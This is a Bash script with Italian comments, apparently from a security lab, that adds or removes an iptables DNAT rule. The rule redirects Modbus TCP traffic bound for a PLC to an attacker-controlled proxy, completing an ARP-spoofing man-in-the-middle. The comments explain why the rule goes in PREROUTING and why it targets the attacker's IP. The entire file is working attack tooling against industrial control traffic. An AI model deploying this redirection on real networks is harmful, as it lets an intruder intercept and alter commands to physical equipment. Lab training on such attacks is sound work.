#!/usr/bin/env bash
#
# Reindirizza le richieste dirette al PLC verso il proxy (DNAT).
#
#   sh /app/dnat.sh up      # plc:502 -> <mio IP>:15020
#   sh /app/dnat.sh down    # rimuove la regola
#
# Va lanciato dentro il container l5-attacker (ha iptables e NET_ADMIN).
#
# Perché serve: l'ARP spoofing fa arrivare i pacchetti al nostro MAC, ma il
# kernel li inoltra al PLC e la console continua a funzionare. Il DNAT li
# consegna invece al proxy. Deve stare in PREROUTING (prima della decisione
# di routing) e puntare all'IP dell'attacker, non a 127.0.0.1: un pacchetto
# che arriva dall'interfaccia con destinazione loopback viene scartato.
#
set -euo pipefail

ACTION="${1:-up}"

PLC_IP=$(getent hosts plc | awk '{print $1}' | head -1)
MY_IP=$(ip -4 addr show eth0 | awk '/inet /{print $2}' | cut -d/ -f1)
[ -n "$PLC_IP" ] || { echo "host 'plc' non risolvibile" >&2; exit 1; }

RULE=(-d "$PLC_IP" -p tcp --dport 502 -j DNAT --to-destination "${MY_IP}:15020")

case "$ACTION" in
  up)
    iptables -t nat -C PREROUTING "${RULE[@]}" 2>/dev/null || \
      iptables -t nat -A PREROUTING "${RULE[@]}"
    echo "[dnat] ${PLC_IP}:502 -> ${MY_IP}:15020"
    ;;
  down)
    iptables -t nat -D PREROUTING "${RULE[@]}" 2>/dev/null || true
    echo "[dnat] regola rimossa"
    ;;
  *)
    echo "uso: $0 {up|down}" >&2
    exit 1
    ;;
esac
